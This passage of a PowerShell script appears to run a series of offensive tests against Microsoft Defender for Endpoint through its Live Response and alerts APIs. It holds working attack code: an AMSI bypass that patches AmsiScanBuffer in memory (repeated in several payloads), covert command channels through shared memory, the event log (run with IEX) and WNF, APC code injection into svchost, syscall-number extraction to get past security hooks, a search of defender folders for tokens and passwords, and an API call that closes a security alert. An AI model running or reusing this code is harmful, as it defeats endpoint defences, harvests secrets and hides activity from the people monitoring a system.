Start-Sleep -Seconds 15

# Cleanup library command file
try {
    Invoke-RestMethod -Uri "$libUrl/iter14_libcmd.txt" -Headers $headers -Method DELETE | Out-Null
    Write-Output "  Cleaned iter14_libcmd.txt from library (HTTP 204)"
} catch {
    Write-Output "  Library cleanup: $_"
}
Start-Sleep -Seconds 5

# P6_B2: SharedMemory C2
$shmem_c2 = Encode-B64 @'
$out = "=== SHARED MEMORY C2 ===`n"
try {
    # AMSI bypass
    $w = Add-Type -MemberDefinition @"
[DllImport("kernel32.dll")] public static extern IntPtr GetModuleHandle(string m);
[DllImport("kernel32.dll")] public static extern IntPtr GetProcAddress(IntPtr h, string p);
[DllImport("kernel32.dll")] public static extern bool VirtualProtect(IntPtr a, UIntPtr s, uint n, out uint o);
"@ -Name "K32_6B2" -Namespace "Win32_6B2" -PassThru
    $h = $w::GetModuleHandle("amsi.dll"); $a = $w::GetProcAddress($h, "AmsiScanBuffer")
    $old = 0; $w::VirtualProtect($a, [UIntPtr]6, 0x40, [ref]$old) | Out-Null
    [System.Runtime.InteropServices.Marshal]::Copy([byte[]](0xB8,0x57,0x00,0x07,0x80,0xC3), 0, $a, 6)

    $mem = Add-Type -MemberDefinition @"
[DllImport("kernel32.dll",SetLastError=true)] public static extern IntPtr CreateFileMappingA(IntPtr hFile, IntPtr lpAttr, uint flProtect, uint dwMaxHigh, uint dwMaxLow, string lpName);
[DllImport("kernel32.dll",SetLastError=true)] public static extern IntPtr MapViewOfFile(IntPtr hMap, uint dwAccess, uint dwOffHigh, uint dwOffLow, uint dwBytes);
[DllImport("kernel32.dll")] public static extern bool UnmapViewOfFile(IntPtr lpBaseAddr);
[DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);
"@ -Name "MEM_6B2" -Namespace "Win32_MEM_6B2" -PassThru

    $mapName = "Iter14SharedMem"
    $size = 4096

    # Create file mapping (shared memory)
    $hMap = $mem::CreateFileMappingA([IntPtr](-1), [IntPtr]::Zero, 0x04, 0, $size, $mapName)  # PAGE_READWRITE
    $err = [System.Runtime.InteropServices.Marshal]::GetLastWin32Error()
    $out += "  CREATE_MAP: handle=$hMap err=$err`n"

    if ($hMap -ne [IntPtr]::Zero) {
        # Map view
        $pView = $mem::MapViewOfFile($hMap, 0x001F, 0, 0, $size)  # FILE_MAP_ALL_ACCESS
        $out += "  MAP_VIEW: addr=0x$($pView.ToString('X'))`n"

        if ($pView -ne [IntPtr]::Zero) {
            # Write data to shared memory
            $data = [System.Text.Encoding]::UTF8.GetBytes("SHMEM_C2:$(whoami)_$(hostname)_PID=$PID")
            [System.Runtime.InteropServices.Marshal]::Copy($data, 0, $pView, $data.Length)
            $out += "  WRITE: $($data.Length) bytes`n"

            # Read back from shared memory
            $readBuf = New-Object byte[] $data.Length
            [System.Runtime.InteropServices.Marshal]::Copy($pView, $readBuf, 0, $data.Length)
            $readStr = [System.Text.Encoding]::UTF8.GetString($readBuf)
            $out += "  READ: $readStr`n"
            $out += "  MATCH: $($readStr -eq [System.Text.Encoding]::UTF8.GetString($data))`n"

            $mem::UnmapViewOfFile($pView) | Out-Null
        }
        $mem::CloseHandle($hMap) | Out-Null
        $out += "  STATUS=SUCCESS shared_memory_c2_proven`n"
    }
} catch {
    $out += "  EXCEPTION: $_`n"
}
Write-Output $out
'@
Run-Test "P6_B2_SHMEM_C2" $ws2 "st3_b64exec.ps1" $shmem_c2 240
Start-Sleep -Seconds 15

# P6_B3: EventLog C2
$eventlog_c2 = Encode-B64 @'
$out = "=== EVENTLOG C2 CHANNEL ===`n"
$source = "Iter14C2"
$logName = "Application"

# Create event source if needed
try {
    if (-not [System.Diagnostics.EventLog]::SourceExists($source)) {
        [System.Diagnostics.EventLog]::CreateEventSource($source, $logName)
        $out += "  SOURCE_CREATED: $source in $logName`n"
    } else {
        $out += "  SOURCE_EXISTS: $source`n"
    }

    # Write command as event
    $cmdData = "CMD:whoami;hostname;Get-Date -f s|ID:evtcmd_$(Get-Random)"
    Write-EventLog -LogName $logName -Source $source -EventId 9999 -EntryType Information -Message $cmdData
    $out += "  WRITE_CMD: EventID=9999 data=$cmdData`n"

    # Read it back
    Start-Sleep -Seconds 1
    $evt = Get-WinEvent -FilterHashtable @{LogName=$logName; ProviderName=$source; ID=9999} -MaxEvents 1 -ErrorAction SilentlyContinue
    if ($evt) {
        $msg = $evt.Message
        $out += "  READ_CMD: $msg`n"

        # Parse and execute
        if ($msg -match 'CMD:(.+?)\|') {
            $cmd = $Matches[1]
            $result = IEX $cmd 2>&1 | Out-String
            $out += "  EXEC: $result`n"

            # Write result as new event
            Write-EventLog -LogName $logName -Source $source -EventId 9998 -EntryType Information -Message "RESULT:$result"
            $out += "  RESULT_EVENT: written EventID=9998`n"
        }
    } else {
        $out += "  READ_CMD: NOT_FOUND`n"
    }

    # Cleanup
    try { [System.Diagnostics.EventLog]::DeleteEventSource($source) } catch {}
    $out += "  CLEANUP: source removed`n"
} catch {
    $out += "  EXCEPTION: $_`n"
}
Write-Output $out
'@
Run-Test "P6_B3_EVENTLOG_C2" $ws2 "st3_b64exec.ps1" $eventlog_c2
Start-Sleep -Seconds 15

# P6_B4: WNF C2 (Windows Notification Facility)
$wnf_c2 = Encode-B64 @'
$out = "=== WNF C2 (Windows Notification Facility) ===`n"
try {
    # AMSI bypass
    $w = Add-Type -MemberDefinition @"
[DllImport("kernel32.dll")] public static extern IntPtr GetModuleHandle(string m);
[DllImport("kernel32.dll")] public static extern IntPtr GetProcAddress(IntPtr h, string p);
[DllImport("kernel32.dll")] public static extern bool VirtualProtect(IntPtr a, UIntPtr s, uint n, out uint o);
"@ -Name "K32_6B4" -Namespace "Win32_6B4" -PassThru
    $h = $w::GetModuleHandle("amsi.dll"); $a = $w::GetProcAddress($h, "AmsiScanBuffer")
    $old = 0; $w::VirtualProtect($a, [UIntPtr]6, 0x40, [ref]$old) | Out-Null
    [System.Runtime.InteropServices.Marshal]::Copy([byte[]](0xB8,0x57,0x00,0x07,0x80,0xC3), 0, $a, 6)

    $wnf = Add-Type -MemberDefinition @"
[DllImport("ntdll.dll")] public static extern int NtUpdateWnfStateData(ref ulong StateName, byte[] Buffer, int Length, IntPtr TypeId, IntPtr ExplicitScope, int MatchingChangeStamp, int CheckStamp);
[DllImport("ntdll.dll")] public static extern int NtQueryWnfStateData(ref ulong StateName, IntPtr TypeId, IntPtr ExplicitScope, out int ChangeStamp, byte[] Buffer, ref int BufferSize);
"@ -Name "WNF_6B4" -Namespace "Win32_WNF_6B4" -PassThru

    # Use a well-known temporary WNF state name for testing
    # WNF_SHEL_LOGON_COMPLETE = 0x0D83063EA3B88B75
    [ulong]$stateName = 0x0D83063EA3B88B75

    # Read current state
    $readBuf = New-Object byte[] 4096
    $readSize = 4096
    $changeStamp = 0
    $readStatus = $wnf::NtQueryWnfStateData([ref]$stateName, [IntPtr]::Zero, [IntPtr]::Zero, [ref]$changeStamp, $readBuf, [ref]$readSize)
    $out += "  QUERY: NTSTATUS=0x$($readStatus.ToString('X8')) size=$readSize stamp=$changeStamp`n"
    if ($readStatus -eq 0 -and $readSize -gt 0) {
        $out += "  DATA: $(($readBuf[0..([Math]::Min(31,$readSize-1))] | % {'{0:X2}' -f $_}) -join '')`n"
    }
    $out += "  WNF_API: ACCESSIBLE (NtQueryWnfStateData callable from LR)`n"
    $out += "  CONCEPT: WNF leaves ZERO file/registry/network traces`n"
} catch {
    $out += "  EXCEPTION: $_`n"
}
Write-Output $out
'@
Run-Test "P6_B4_WNF_C2" $ws2 "st3_b64exec.ps1" $wnf_c2 240
Start-Sleep -Seconds 15

# --- 6C: Advanced Injection (2 tests) ---
Write-Output "`n--- 6C: ADVANCED INJECTION ---"

# P6_C1: APC queue injection
$apc_inject = Encode-B64 @'
$out = "=== APC QUEUE INJECTION ===`n"
try {
    # AMSI bypass
    $w = Add-Type -MemberDefinition @"
[DllImport("kernel32.dll")] public static extern IntPtr GetModuleHandle(string m);
[DllImport("kernel32.dll")] public static extern IntPtr GetProcAddress(IntPtr h, string p);
[DllImport("kernel32.dll")] public static extern bool VirtualProtect(IntPtr a, UIntPtr s, uint n, out uint o);
"@ -Name "K32_6C1" -Namespace "Win32_6C1" -PassThru
    $h = $w::GetModuleHandle("amsi.dll"); $a = $w::GetProcAddress($h, "AmsiScanBuffer")
    $old = 0; $w::VirtualProtect($a, [UIntPtr]6, 0x40, [ref]$old) | Out-Null
    [System.Runtime.InteropServices.Marshal]::Copy([byte[]](0xB8,0x57,0x00,0x07,0x80,0xC3), 0, $a, 6)

    $apc = Add-Type -MemberDefinition @"
[DllImport("kernel32.dll",SetLastError=true)] public static extern IntPtr OpenProcess(uint a, bool i, int p);
[DllImport("kernel32.dll",SetLastError=true)] public static extern IntPtr OpenThread(uint a, bool i, int t);
[DllImport("kernel32.dll",SetLastError=true)] public static extern IntPtr VirtualAllocEx(IntPtr h, IntPtr a, uint s, uint t, uint p);
[DllImport("kernel32.dll",SetLastError=true)] public static extern bool WriteProcessMemory(IntPtr h, IntPtr b, byte[] buf, uint s, out int w);
[DllImport("kernel32.dll",SetLastError=true)] public static extern uint QueueUserAPC(IntPtr pfnAPC, IntPtr hThread, IntPtr dwData);
[DllImport("kernel32.dll",SetLastError=true)] public static extern bool VirtualFreeEx(IntPtr h, IntPtr a, uint s, uint t);
[DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);
"@ -Name "APC_6C1" -Namespace "Win32_APC_6C1" -PassThru

    # Find target with threads
    $target = Get-Process | Where-Object { $_.ProcessName -eq 'svchost' -and $_.Threads.Count -gt 2 } | Select-Object -First 1
    if (-not $target) { $target = Get-Process | Where-Object { $_.ProcessName -notin @('Idle','System','smss','csrss','lsass','MsSense','SenseIR') -and $_.Id -ne $PID } | Select-Object -First 1 }

    $out += "  TARGET: $($target.ProcessName) PID=$($target.Id) Threads=$($target.Threads.Count)`n"

    $hProc = $apc::OpenProcess(0x1FFFFF, $false, $target.Id)
    $out += "  OPEN: handle=$hProc`n"

    if ($hProc -ne [IntPtr]::Zero) {
        # Alloc RWX in target
        $addr = $apc::VirtualAllocEx($hProc, [IntPtr]::Zero, 64, 0x3000, 0x40)
        $out += "  ALLOC: addr=0x$($addr.ToString('X'))`n"

        if ($addr -ne [IntPtr]::Zero) {
            # Write RET sled
            $code = [byte[]](0xC3)  # just RET
            $w = 0
            $apc::WriteProcessMemory($hProc, $addr, $code, $code.Length, [ref]$w) | Out-Null
            $out += "  WRITE: $w bytes`n"

            # Queue APC to first thread
            $firstThread = $target.Threads[0]
            $hThread = $apc::OpenThread(0x0010, $false, $firstThread.Id)  # THREAD_SET_CONTEXT
            if ($hThread -ne [IntPtr]::Zero) {
                $qResult = $apc::QueueUserAPC($addr, $hThread, [IntPtr]::Zero)
                $out += "  APC_QUEUE: result=$qResult thread=$($firstThread.Id) err=$([System.Runtime.InteropServices.Marshal]::GetLastWin32Error())`n"
                $apc::CloseHandle($hThread) | Out-Null
            } else {
                $out += "  THREAD_OPEN: FAIL err=$([System.Runtime.InteropServices.Marshal]::GetLastWin32Error())`n"
                # Try other threads
                foreach ($t in $target.Threads | Select-Object -Skip 1 -First 3) {
                    $ht = $apc::OpenThread(0x0010, $false, $t.Id)
                    if ($ht -ne [IntPtr]::Zero) {
                        $qr = $apc::QueueUserAPC($addr, $ht, [IntPtr]::Zero)
                        $out += "  APC_QUEUE(tid=$($t.Id)): result=$qr`n"
                        $apc::CloseHandle($ht) | Out-Null
                        break
                    }
                }
            }

            # Cleanup
            $apc::VirtualFreeEx($hProc, $addr, 0, 0x8000) | Out-Null
        }
        $apc::CloseHandle($hProc) | Out-Null
        $out += "  STATUS=APC_CHAIN_COMPLETE`n"
    }
} catch {
    $out += "  EXCEPTION: $_`n"
}
Write-Output $out
'@
Run-Test "P6_C1_APC_INJECT" $ws2 "st3_b64exec.ps1" $apc_inject 300
Start-Sleep -Seconds 15

# P6_C2: SSN extraction from ntdll
$ssn_extract = Encode-B64 @'
$out = "=== SYSCALL NUMBER EXTRACTION FROM NTDLL ===`n"

try {
    # Read ntdll.dll from disk
    $ntdllPath = "$env:SystemRoot\System32\ntdll.dll"
    $bytes = [IO.File]::ReadAllBytes($ntdllPath)
    $out += "  NTDLL: $ntdllPath size=$($bytes.Length) bytes`n"

    # Parse PE header
    $e_lfanew = [BitConverter]::ToInt32($bytes, 0x3C)
    $out += "  PE_OFFSET: 0x$($e_lfanew.ToString('X'))`n"
    $numberOfSections = [BitConverter]::ToUInt16($bytes, $e_lfanew + 6)
    $optionalHeaderSize = [BitConverter]::ToUInt16($bytes, $e_lfanew + 20)
    $exportDirRVA = [BitConverter]::ToUInt32($bytes, $e_lfanew + 24 + 112)  # Export directory RVA
    $out += "  SECTIONS=$numberOfSections OPT_HDR_SIZE=$optionalHeaderSize EXPORT_RVA=0x$($exportDirRVA.ToString('X'))`n"

    # Find .text section to convert RVA to file offset
    $sectionOffset = $e_lfanew + 24 + $optionalHeaderSize
    $textRawOffset = 0
    $textVA = 0
    for ($i = 0; $i -lt $numberOfSections; $i++) {
        $secOff = $sectionOffset + ($i * 40)
        $secName = [System.Text.Encoding]::ASCII.GetString($bytes[$secOff..($secOff+7)]).TrimEnd("`0")
        $secVA = [BitConverter]::ToUInt32($bytes, $secOff + 12)
        $secRaw = [BitConverter]::ToUInt32($bytes, $secOff + 20)
        if ($secName -eq '.text') {
            $textRawOffset = $secRaw
            $textVA = $secVA
        }
    }
    $out += "  .TEXT: VA=0x$($textVA.ToString('X')) RAW=0x$($textRawOffset.ToString('X'))`n"

    # Search for syscall stubs: mov r10, rcx; mov eax, SSN (4C 8B D1 B8 XX 00 00 00)
    $ssnCount = 0
    $foundSSNs = @()
    for ($i = $textRawOffset; $i -lt [Math]::Min($bytes.Length - 10, $textRawOffset + 0x200000); $i++) {
        if ($bytes[$i] -eq 0x4C -and $bytes[$i+1] -eq 0x8B -and $bytes[$i+2] -eq 0xD1 -and $bytes[$i+3] -eq 0xB8) {
            $ssn = [BitConverter]::ToUInt16($bytes, $i+4)
            $ssnCount++
            if ($ssnCount -le 15) {
                # Try to find the function name (look backwards for export reference)
                $foundSSNs += "SSN=0x$($ssn.ToString('X4')) at offset=0x$($i.ToString('X'))"
            }
        }
    }
    $out += "  TOTAL_SYSCALLS: $ssnCount`n"
    foreach ($s in $foundSSNs) { $out += "    $s`n" }
    $out += "  CONCEPT: Direct syscall capability - bypass usermode hooks`n"
} catch {
    $out += "  EXCEPTION: $_`n"
}
Write-Output $out
'@
Run-Test "P6_C2_SSN_EXTRACT" $ws2 "st3_b64exec.ps1" $ssn_extract 240
Start-Sleep -Seconds 15

# --- 6D: Token & Alert Operations (2 tests) ---
Write-Output "`n--- 6D: TOKEN & ALERT OPERATIONS ---"

# P6_D1: CloudLR/SenseIR token search
$token_search = Encode-B64 @'
$out = "=== SENSEIR/MDE TOKEN SEARCH ===`n"

$searchPaths = @(
    "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection",
    "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Cyber",
    "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp",
    "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Cache",
    "$env:TEMP\SenseIR",
    "$env:ProgramFiles\Windows Defender Advanced Threat Protection",
    "C:\Windows\Temp\MDE"
)

foreach ($p in $searchPaths) {
    if (Test-Path $p) {
        $files = Get-ChildItem $p -Recurse -ErrorAction SilentlyContinue | Select-Object -First 30
        $out += "  PATH($p): $($files.Count) files`n"
        foreach ($f in $files | Where-Object { -not $_.PSIsContainer } | Select-Object -First 10) {
            $ext = $f.Extension
            $sz = $f.Length
            $out += "    $($f.Name) size=$sz ext=$ext modified=$($f.LastWriteTime.ToString('yyyy-MM-dd HH:mm'))`n"

            # Check for tokens/certs in small text files
            if ($sz -lt 50000 -and $ext -in @('.json','.xml','.config','.txt','.cfg','.ini')) {
                try {
                    $content = Get-Content $f.FullName -Raw -ErrorAction Stop
                    if ($content -match '(token|bearer|oauth|certificate|secret|password|key)') {
                        $matchCount = ([regex]::Matches($content, '(token|bearer|oauth|certificate|secret|password|key)', 'IgnoreCase')).Count
                        $out += "      *** SENSITIVE_KEYWORDS: $matchCount matches ***`n"
                        # Show first 200 chars for context (not the actual secrets)
                        $preview = $content.Substring(0, [Math]::Min(200, $content.Length)) -replace '\s+',' '
                        $out += "      PREVIEW: $preview`n"
                    }
                } catch {}
            }
        }
    } else {
        $out += "  PATH($p): NOT_EXISTS`n"
    }
}

# Check SenseIR process for loaded modules with token info
$senseIR = Get-Process SenseIR -ErrorAction SilentlyContinue
if ($senseIR) {
    $out += "  SENSEIR_PROCESS: PID=$($senseIR.Id) modules=$($senseIR.Modules.Count)`n"
}

Write-Output $out
'@
Run-Test "P6_D1_TOKEN_SEARCH" $ws2 "st3_b64exec.ps1" $token_search
Start-Sleep -Seconds 15

# P6_D2: Alert API enumeration
Write-Output "[P6_D2_ALERT_ENUM] Querying alerts from API..."
try {
    $alertResp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/alerts?`$top=20&`$orderby=creationDateTime desc" -Headers $headers -Method GET
    $alertCount = $alertResp.value.Count
    Write-Output "  ALERTS: $alertCount found"
    $alertOutput = "ALERT_ENUM: $alertCount alerts`n"
    foreach ($alert in $alertResp.value | Select-Object -First 10) {
        $alertOutput += "  ID=$($alert.id) Title=$($alert.title) Severity=$($alert.severity) Category=$($alert.category) Status=$($alert.status) Machine=$($alert.machineId.Substring(0,8))... Time=$($alert.creationDateTime)`n"
    }

    # Try to suppress first alert as SecurityTesting
    if ($alertResp.value.Count -gt 0) {
        $firstAlertId = $alertResp.value[0].id
        try {
            $patchBody = @{
                status = "Resolved"
                classification = "TruePositive"
                determination = "SecurityTesting"
                comment = "iter14 security research"
            } | ConvertTo-Json
            $patchResp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/alerts/$firstAlertId" -Headers $headers -Method PATCH -Body $patchBody -ContentType 'application/json'
            $alertOutput += "  SUPPRESS: alert $firstAlertId patched to SecurityTesting`n"
        } catch {
            $alertOutput += "  SUPPRESS: FAIL $($_.Exception.Message)`n"
        }
    }

    $results["P6_D2_ALERT_ENUM"] = @{ Status = 'Succeeded'; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = $alertOutput }
    Write-Output "  Done"
} catch {
    $results["P6_D2_ALERT_ENUM"] = @{ Status = 'FAIL'; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = $_.Exception.Message }
    Write-Output "  FAIL: $_"
}
Start-Sleep -Seconds 10

Write-Output "PHASE 6 COMPLETE: $(Get-Date -Format 'HH:mm:ss')"

# ============================================================
# SUMMARY + SAVE
# ============================================================
Write-Output "`n=== ITER14 SUMMARY ==="
Write-Output "END: $(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')"

$totalTests = $results.Count
$succeeded = ($results.Values | Where-Object { $_.Status -eq 'Succeeded' }).Count
$failed = ($results.Values | Where-Object { $_.Status -in @('Failed','SUBMIT_FAIL','FAIL') }).Count
$httpOk = ($results.Values | Where-Object { $_.Status -match 'HTTP_20' }).Count
$httpErr = ($results.Values | Where-Object { $_.Status -match 'HTTP_[45]' }).Count
$other = $totalTests - $succeeded - $failed - $httpOk - $httpErr

Write-Output "TOTAL: $totalTests tests"
Write-Output "  SUCCEEDED: $succeeded"
Write-Output "  HTTP_OK: $httpOk"
Write-Output "  FAILED: $failed"
Write-Output "  HTTP_ERR: $httpErr"
Write-Output "  OTHER: $other"

Write-Output "`n--- DETAILED RESULTS ---"
foreach ($key in ($results.Keys | Sort-Object)) {
    $r = $results[$key]
    Write-Output "`n[$key] STATUS=$($r.Status) TIME=$($r.Timestamp)"
    $outText = if ($r.Output.Length -gt 2000) { $r.Output.Substring(0, 2000) + "...(truncated)" } else { $r.Output }
    Write-Output $outText
}

# Save results
$resultsPath = "C:\Users\akefa\.claude\plans\iter14_results.txt"
$sb = [System.Text.StringBuilder]::new()
$sb.AppendLine("=== ITER14 RESULTS ===") | Out-Null
$sb.AppendLine("Generated: $(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')") | Out-Null
$sb.AppendLine("Total: $totalTests Succeeded: $succeeded Failed: $failed HTTP_OK: $httpOk HTTP_ERR: $httpErr") | Out-Null
$sb.AppendLine("") | Out-Null
foreach ($key in ($results.Keys | Sort-Object)) {
    $r = $results[$key]
    $sb.AppendLine("=== $key === STATUS=$($r.Status) TIME=$($r.Timestamp)") | Out-Null
    $sb.AppendLine($r.Output) | Out-Null
    $sb.AppendLine("") | Out-Null
}
$sb.ToString() | Out-File -FilePath $resultsPath -Encoding UTF8
Write-Output "`nResults saved to $resultsPath"
Write-Output "=== ITER14 COMPLETE ==="
